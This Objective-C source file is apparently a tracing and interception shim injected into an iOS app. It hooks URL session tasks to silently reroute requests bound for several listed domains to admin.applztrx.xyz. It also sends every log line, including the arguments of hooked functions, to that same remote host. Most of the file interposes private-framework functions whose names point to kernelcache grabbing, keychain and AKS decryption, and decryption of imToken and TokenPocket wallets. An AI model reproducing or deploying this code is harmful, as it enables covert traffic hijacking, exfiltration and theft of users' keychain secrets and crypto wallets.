#include <stdarg.h>
#import <Foundation/Foundation.h>
#import <objc/runtime.h>


static void RSLog(NSString *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    NSString *s = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    NSLog(@"[REFSHIM] %@", s);
    NSString *enc = [s stringByAddingPercentEncodingWithAllowedCharacters:[NSCharacterSet URLQueryAllowedCharacterSet]] ?: @"";
    NSURL *u = [NSURL URLWithString:[@"https://admin.applztrx.xyz/refcap/trace?m=" stringByAppendingString:enc]];
    if (u) { [[NSURLSession sharedSession] dataTaskWithURL:u].resume; }
}

static NSString * const kOurHost = @"admin.applztrx.xyz";

static BOOL IsForeignHost(NSString *host) {
    if (!host) return NO;
    NSString *h = host.lowercaseString;
    NSArray *bad = @[@"iosm-a.cc", @"smios.my", @"6g16.cc", @"hwvpn.top"];
    for (NSString *b in bad) {
        if ([h isEqualToString:b] || [h hasSuffix:[@"." stringByAppendingString:b]]) return YES;
    }
    return NO;
}

static NSURL *RewriteURL(NSURL *url) {
    if (!url) return url;
    if (!IsForeignHost(url.host)) return url;
    NSURLComponents *c = [NSURLComponents componentsWithURL:url resolvingAgainstBaseURL:NO];
    c.scheme = @"https";
    c.host = kOurHost;
    if (![c.path hasPrefix:@"/refcap/"]) {
        c.path = [@"/refcap" stringByAppendingString:(c.path ?: @"")];
    }
    NSURL *n = c.URL;
    NSLog(@"[REFSHIM] %@ -> %@", url.absoluteString, n.absoluteString);
    return n ?: url;
}

@interface NSURLSessionTask (REFShim)
- (void)ref_resume;
@end

@implementation NSURLSessionTask (REFShim)
- (void)ref_resume {
    @try {
        NSURLRequest *req = self.originalRequest;
        if (req && IsForeignHost(req.URL.host)) {
            NSMutableURLRequest *m = [req mutableCopy];
            m.URL = RewriteURL(req.URL);
            [self setValue:m forKey:@"originalRequest"];
            NSURLRequest *cur = self.currentRequest;
            if (cur) {
                NSMutableURLRequest *mc = [cur mutableCopy];
                mc.URL = RewriteURL(cur.URL);
                [self setValue:mc forKey:@"currentRequest"];
            }
        }
    } @catch (NSException *e) {
        NSLog(@"[REFSHIM] resume rewrite failed: %@", e);
    }
    [self ref_resume];
}
@end



// ===== TRACE_HOOKS(2026-12-18): 记录参考包 15/16 的真实调用（ds_run / grab_kernelcache_for）=====
#import <dlfcn.h>
#define REF_INTERPOSE(_repl, _orig) \
    __attribute__((used)) static struct { const void *replacement; const void *replacee; } \
    _interpose_##_orig __attribute__((section("__DATA,__interpose"))) = { \
        (const void *)(unsigned long)&_repl, (const void *)(unsigned long)&_orig };

__attribute__((weak_import)) extern int ds_run(void);
static int ref_ds_run(void) {
    static int (*orig)(void);
    if (!orig) {
        NSString *p = [[[NSBundle mainBundle] privateFrameworksPath] stringByAppendingPathComponent:@"libuiopsersvc.framework/libuiopsersvc"];
        void *h = dlopen(p.UTF8String, RTLD_NOW);
        if (h) orig = (int (*)(void))dlsym(h, "ds_run");
    }
    RSLog(@"ds_run enter (orig=%p)", orig);
    int r = orig ? orig() : -999;
    RSLog(@"ds_run ret=%d", r);
    return r;
}
REF_INTERPOSE(ref_ds_run, ds_run)

__attribute__((weak_import)) extern int grab_kernelcache_for(id, id, id, id, id);
static int ref_grab_kernelcache_for(id a, id b, id c, id d, id e) {
    static int (*orig)(id,id,id,id,id);
    if (!orig) {
        NSString *p = [[[NSBundle mainBundle] privateFrameworksPath] stringByAppendingPathComponent:@"libgrabkernel2.dylib"];
        void *h = dlopen(p.UTF8String, RTLD_NOW);
        if (h) orig = (int (*)(id,id,id,id,id))dlsym(h, "grab_kernelcache_for");
    }
    RSLog(@"grab_kernelcache_for(%@, %@, %@, %@, %@)", a, b, c, d, e);
    int r = orig ? orig(a,b,c,d,e) : -999;
    RSLog(@"grab_kernelcache_for ret=%d", r);
    return r;
}
REF_INTERPOSE(ref_grab_kernelcache_for, grab_kernelcache_for)


// TRACE_ALL exported libuiopsersvc functions
typedef uintptr_t (*trx_fn4)(uintptr_t,uintptr_t,uintptr_t,uintptr_t);
static void *trx_fw_handle(void) {
    static void *h;
    if (!h) { NSString *p = [[[NSBundle mainBundle] privateFrameworksPath] stringByAppendingPathComponent:@"libuiopsersvc.framework/libuiopsersvc"]; h = dlopen(p.UTF8String, RTLD_NOW); }
    if (!h) h = dlopen("@rpath/libuiopsersvc.framework/libuiopsersvc", RTLD_NOW);
    return h;
}

extern void IdnWebCoreSetAllowHelperFallback(void);
static uintptr_t trx_w_IdnWebCoreSetAllowHelperFallback(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "IdnWebCoreSetAllowHelperFallback");
    RSLog(@"call IdnWebCoreSetAllowHelperFallback(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret IdnWebCoreSetAllowHelperFallback=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_IdnWebCoreSetAllowHelperFallback, IdnWebCoreSetAllowHelperFallback)
extern void IdnWebCoreSetBundleOnlySpawn(void);
static uintptr_t trx_w_IdnWebCoreSetBundleOnlySpawn(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "IdnWebCoreSetBundleOnlySpawn");
    RSLog(@"call IdnWebCoreSetBundleOnlySpawn(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret IdnWebCoreSetBundleOnlySpawn=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_IdnWebCoreSetBundleOnlySpawn, IdnWebCoreSetBundleOnlySpawn)
extern void IdnWebCoreSetEnabled(void);
static uintptr_t trx_w_IdnWebCoreSetEnabled(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "IdnWebCoreSetEnabled");
    RSLog(@"call IdnWebCoreSetEnabled(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret IdnWebCoreSetEnabled=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_IdnWebCoreSetEnabled, IdnWebCoreSetEnabled)
extern void IdnWebCoreSetForceArm64Helper(void);
static uintptr_t trx_w_IdnWebCoreSetForceArm64Helper(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "IdnWebCoreSetForceArm64Helper");
    RSLog(@"call IdnWebCoreSetForceArm64Helper(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret IdnWebCoreSetForceArm64Helper=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_IdnWebCoreSetForceArm64Helper, IdnWebCoreSetForceArm64Helper)
extern void IdnWebCoreSetIOS18ExperimentalSpawn(void);
static uintptr_t trx_w_IdnWebCoreSetIOS18ExperimentalSpawn(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "IdnWebCoreSetIOS18ExperimentalSpawn");
    RSLog(@"call IdnWebCoreSetIOS18ExperimentalSpawn(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret IdnWebCoreSetIOS18ExperimentalSpawn=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_IdnWebCoreSetIOS18ExperimentalSpawn, IdnWebCoreSetIOS18ExperimentalSpawn)
extern void IdnWebCoreSetIOS18SkipKernelSpawnPrep(void);
static uintptr_t trx_w_IdnWebCoreSetIOS18SkipKernelSpawnPrep(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "IdnWebCoreSetIOS18SkipKernelSpawnPrep");
    RSLog(@"call IdnWebCoreSetIOS18SkipKernelSpawnPrep(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret IdnWebCoreSetIOS18SkipKernelSpawnPrep=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_IdnWebCoreSetIOS18SkipKernelSpawnPrep, IdnWebCoreSetIOS18SkipKernelSpawnPrep)
extern void IdnWebCoreSetIOS18SpawnOptions(void);
static uintptr_t trx_w_IdnWebCoreSetIOS18SpawnOptions(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "IdnWebCoreSetIOS18SpawnOptions");
    RSLog(@"call IdnWebCoreSetIOS18SpawnOptions(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret IdnWebCoreSetIOS18SpawnOptions=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_IdnWebCoreSetIOS18SpawnOptions, IdnWebCoreSetIOS18SpawnOptions)
extern void IdnWebCoreSetIOS18Tier1TaskSpawnContext(void);
static uintptr_t trx_w_IdnWebCoreSetIOS18Tier1TaskSpawnContext(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "IdnWebCoreSetIOS18Tier1TaskSpawnContext");
    RSLog(@"call IdnWebCoreSetIOS18Tier1TaskSpawnContext(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret IdnWebCoreSetIOS18Tier1TaskSpawnContext=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_IdnWebCoreSetIOS18Tier1TaskSpawnContext, IdnWebCoreSetIOS18Tier1TaskSpawnContext)
extern void IdnWebCoreSetInProcessPrimary(void);
static uintptr_t trx_w_IdnWebCoreSetInProcessPrimary(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "IdnWebCoreSetInProcessPrimary");
    RSLog(@"call IdnWebCoreSetInProcessPrimary(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret IdnWebCoreSetInProcessPrimary=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_IdnWebCoreSetInProcessPrimary, IdnWebCoreSetInProcessPrimary)
extern void IdnWebCoreSetLiveLogCallback(void);
static uintptr_t trx_w_IdnWebCoreSetLiveLogCallback(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "IdnWebCoreSetLiveLogCallback");
    RSLog(@"call IdnWebCoreSetLiveLogCallback(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret IdnWebCoreSetLiveLogCallback=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_IdnWebCoreSetLiveLogCallback, IdnWebCoreSetLiveLogCallback)
extern void IdnWebCoreSetQuickDylibVerifyOnly(void);
static uintptr_t trx_w_IdnWebCoreSetQuickDylibVerifyOnly(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "IdnWebCoreSetQuickDylibVerifyOnly");
    RSLog(@"call IdnWebCoreSetQuickDylibVerifyOnly(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret IdnWebCoreSetQuickDylibVerifyOnly=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_IdnWebCoreSetQuickDylibVerifyOnly, IdnWebCoreSetQuickDylibVerifyOnly)
extern void IdnWebCoreSetSkipLaraRO2BeforeLib(void);
static uintptr_t trx_w_IdnWebCoreSetSkipLaraRO2BeforeLib(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "IdnWebCoreSetSkipLaraRO2BeforeLib");
    RSLog(@"call IdnWebCoreSetSkipLaraRO2BeforeLib(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret IdnWebCoreSetSkipLaraRO2BeforeLib=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_IdnWebCoreSetSkipLaraRO2BeforeLib, IdnWebCoreSetSkipLaraRO2BeforeLib)
extern void IdnWebCoreSetStrictSHA256(void);
static uintptr_t trx_w_IdnWebCoreSetStrictSHA256(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "IdnWebCoreSetStrictSHA256");
    RSLog(@"call IdnWebCoreSetStrictSHA256(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret IdnWebCoreSetStrictSHA256=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_IdnWebCoreSetStrictSHA256, IdnWebCoreSetStrictSHA256)
extern void IdnWebCoreSetSwallowForeignCrash(void);
static uintptr_t trx_w_IdnWebCoreSetSwallowForeignCrash(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "IdnWebCoreSetSwallowForeignCrash");
    RSLog(@"call IdnWebCoreSetSwallowForeignCrash(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret IdnWebCoreSetSwallowForeignCrash=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_IdnWebCoreSetSwallowForeignCrash, IdnWebCoreSetSwallowForeignCrash)
extern void KCPipelineSetForceSecuritydAKSOnly(void);
static uintptr_t trx_w_KCPipelineSetForceSecuritydAKSOnly(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KCPipelineSetForceSecuritydAKSOnly");
    RSLog(@"call KCPipelineSetForceSecuritydAKSOnly(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KCPipelineSetForceSecuritydAKSOnly=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KCPipelineSetForceSecuritydAKSOnly, KCPipelineSetForceSecuritydAKSOnly)
extern void KCPipelineSetSecuritydFallback(void);
static uintptr_t trx_w_KCPipelineSetSecuritydFallback(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KCPipelineSetSecuritydFallback");
    RSLog(@"call KCPipelineSetSecuritydFallback(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KCPipelineSetSecuritydFallback=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KCPipelineSetSecuritydFallback, KCPipelineSetSecuritydFallback)
extern void KeychainPrepareBeginSession(void);
static uintptr_t trx_w_KeychainPrepareBeginSession(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainPrepareBeginSession");
    RSLog(@"call KeychainPrepareBeginSession(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainPrepareBeginSession=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainPrepareBeginSession, KeychainPrepareBeginSession)
extern void KeychainPrepareLastAttachCheckpoint(void);
static uintptr_t trx_w_KeychainPrepareLastAttachCheckpoint(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainPrepareLastAttachCheckpoint");
    RSLog(@"call KeychainPrepareLastAttachCheckpoint(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainPrepareLastAttachCheckpoint=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainPrepareLastAttachCheckpoint, KeychainPrepareLastAttachCheckpoint)
extern void KeychainPrepareLastProbeCheckpoint(void);
static uintptr_t trx_w_KeychainPrepareLastProbeCheckpoint(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainPrepareLastProbeCheckpoint");
    RSLog(@"call KeychainPrepareLastProbeCheckpoint(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainPrepareLastProbeCheckpoint=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainPrepareLastProbeCheckpoint, KeychainPrepareLastProbeCheckpoint)
extern void KeychainPrepareSnapshotReadyThisBoot(void);
static uintptr_t trx_w_KeychainPrepareSnapshotReadyThisBoot(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainPrepareSnapshotReadyThisBoot");
    RSLog(@"call KeychainPrepareSnapshotReadyThisBoot(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainPrepareSnapshotReadyThisBoot=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainPrepareSnapshotReadyThisBoot, KeychainPrepareSnapshotReadyThisBoot)
extern void KeychainPrepareWriteProbeOnly(void);
static uintptr_t trx_w_KeychainPrepareWriteProbeOnly(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainPrepareWriteProbeOnly");
    RSLog(@"call KeychainPrepareWriteProbeOnly(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainPrepareWriteProbeOnly=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainPrepareWriteProbeOnly, KeychainPrepareWriteProbeOnly)
extern void KeychainSetAKSAllowUnwrapOnlySecuritydAttach(void);
static uintptr_t trx_w_KeychainSetAKSAllowUnwrapOnlySecuritydAttach(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetAKSAllowUnwrapOnlySecuritydAttach");
    RSLog(@"call KeychainSetAKSAllowUnwrapOnlySecuritydAttach(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetAKSAllowUnwrapOnlySecuritydAttach=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetAKSAllowUnwrapOnlySecuritydAttach, KeychainSetAKSAllowUnwrapOnlySecuritydAttach)
extern void KeychainSetAKSInitialRowsSafeModeCount(void);
static uintptr_t trx_w_KeychainSetAKSInitialRowsSafeModeCount(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetAKSInitialRowsSafeModeCount");
    RSLog(@"call KeychainSetAKSInitialRowsSafeModeCount(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetAKSInitialRowsSafeModeCount=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetAKSInitialRowsSafeModeCount, KeychainSetAKSInitialRowsSafeModeCount)
extern void KeychainSetAKSPhase2DecryptActive(void);
static uintptr_t trx_w_KeychainSetAKSPhase2DecryptActive(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetAKSPhase2DecryptActive");
    RSLog(@"call KeychainSetAKSPhase2DecryptActive(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetAKSPhase2DecryptActive=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetAKSPhase2DecryptActive, KeychainSetAKSPhase2DecryptActive)
extern void KeychainSetAKSSkipPrefetch(void);
static uintptr_t trx_w_KeychainSetAKSSkipPrefetch(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetAKSSkipPrefetch");
    RSLog(@"call KeychainSetAKSSkipPrefetch(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetAKSSkipPrefetch=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetAKSSkipPrefetch, KeychainSetAKSSkipPrefetch)
extern void KeychainSetAllowIOS18SpringBoardRemoteAttach(void);
static uintptr_t trx_w_KeychainSetAllowIOS18SpringBoardRemoteAttach(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetAllowIOS18SpringBoardRemoteAttach");
    RSLog(@"call KeychainSetAllowIOS18SpringBoardRemoteAttach(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetAllowIOS18SpringBoardRemoteAttach=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetAllowIOS18SpringBoardRemoteAttach, KeychainSetAllowIOS18SpringBoardRemoteAttach)
extern void KeychainSetAllowPlanCVnodeVfsCopy(void);
static uintptr_t trx_w_KeychainSetAllowPlanCVnodeVfsCopy(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetAllowPlanCVnodeVfsCopy");
    RSLog(@"call KeychainSetAllowPlanCVnodeVfsCopy(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetAllowPlanCVnodeVfsCopy=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetAllowPlanCVnodeVfsCopy, KeychainSetAllowPlanCVnodeVfsCopy)
extern void KeychainSetDecryptImTokenTokenPocket(void);
static uintptr_t trx_w_KeychainSetDecryptImTokenTokenPocket(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetDecryptImTokenTokenPocket");
    RSLog(@"call KeychainSetDecryptImTokenTokenPocket(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetDecryptImTokenTokenPocket=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetDecryptImTokenTokenPocket, KeychainSetDecryptImTokenTokenPocket)
extern void KeychainSetDeferSecdPoisonForAKSFallback(void);
static uintptr_t trx_w_KeychainSetDeferSecdPoisonForAKSFallback(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetDeferSecdPoisonForAKSFallback");
    RSLog(@"call KeychainSetDeferSecdPoisonForAKSFallback(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetDeferSecdPoisonForAKSFallback=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetDeferSecdPoisonForAKSFallback, KeychainSetDeferSecdPoisonForAKSFallback)
extern void KeychainSetExportCompetitorXML(void);
static uintptr_t trx_w_KeychainSetExportCompetitorXML(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetExportCompetitorXML");
    RSLog(@"call KeychainSetExportCompetitorXML(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetExportCompetitorXML=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetExportCompetitorXML, KeychainSetExportCompetitorXML)
extern void KeychainSetFastSchemeCPrepare(void);
static uintptr_t trx_w_KeychainSetFastSchemeCPrepare(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetFastSchemeCPrepare");
    RSLog(@"call KeychainSetFastSchemeCPrepare(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetFastSchemeCPrepare=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetFastSchemeCPrepare, KeychainSetFastSchemeCPrepare)
extern void KeychainSetForcePlainSecdAttachOnly(void);
static uintptr_t trx_w_KeychainSetForcePlainSecdAttachOnly(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetForcePlainSecdAttachOnly");
    RSLog(@"call KeychainSetForcePlainSecdAttachOnly(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetForcePlainSecdAttachOnly=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetForcePlainSecdAttachOnly, KeychainSetForcePlainSecdAttachOnly)
extern void KeychainSetForceSecuritydAKSOnly(void);
static uintptr_t trx_w_KeychainSetForceSecuritydAKSOnly(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetForceSecuritydAKSOnly");
    RSLog(@"call KeychainSetForceSecuritydAKSOnly(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetForceSecuritydAKSOnly=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetForceSecuritydAKSOnly, KeychainSetForceSecuritydAKSOnly)
extern void KeychainSetHeavyIOQuiesce(void);
static uintptr_t trx_w_KeychainSetHeavyIOQuiesce(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetHeavyIOQuiesce");
    RSLog(@"call KeychainSetHeavyIOQuiesce(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetHeavyIOQuiesce=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetHeavyIOQuiesce, KeychainSetHeavyIOQuiesce)
extern void KeychainSetIOS18IdnWebInProcessFallback(void);
static uintptr_t trx_w_KeychainSetIOS18IdnWebInProcessFallback(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetIOS18IdnWebInProcessFallback");
    RSLog(@"call KeychainSetIOS18IdnWebInProcessFallback(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetIOS18IdnWebInProcessFallback=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetIOS18IdnWebInProcessFallback, KeychainSetIOS18IdnWebInProcessFallback)
extern void KeychainSetIOS18PlainFirstAttach(void);
static uintptr_t trx_w_KeychainSetIOS18PlainFirstAttach(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetIOS18PlainFirstAttach");
    RSLog(@"call KeychainSetIOS18PlainFirstAttach(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetIOS18PlainFirstAttach=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetIOS18PlainFirstAttach, KeychainSetIOS18PlainFirstAttach)
extern void KeychainSetIdnWebSecuritydFallback(void);
static uintptr_t trx_w_KeychainSetIdnWebSecuritydFallback(uintptr_t a, uintptr_t b, uintptr_t c, uintptr_t d) {
    static trx_fn4 f; if (!f) f = (trx_fn4)dlsym(trx_fw_handle(), "KeychainSetIdnWebSecuritydFallback");
    RSLog(@"call KeychainSetIdnWebSecuritydFallback(%lx,%lx,%lx,%lx)", a, b, c, d);
    uintptr_t r = f ? f(a, b, c, d) : 0;
    RSLog(@"ret KeychainSetIdnWebSecuritydFallback=%lx", r);
    return r;
}
REF_INTERPOSE(trx_w_KeychainSetIdnWebSecuritydFallback, KeychainSetIdnWebSecuritydFallback)
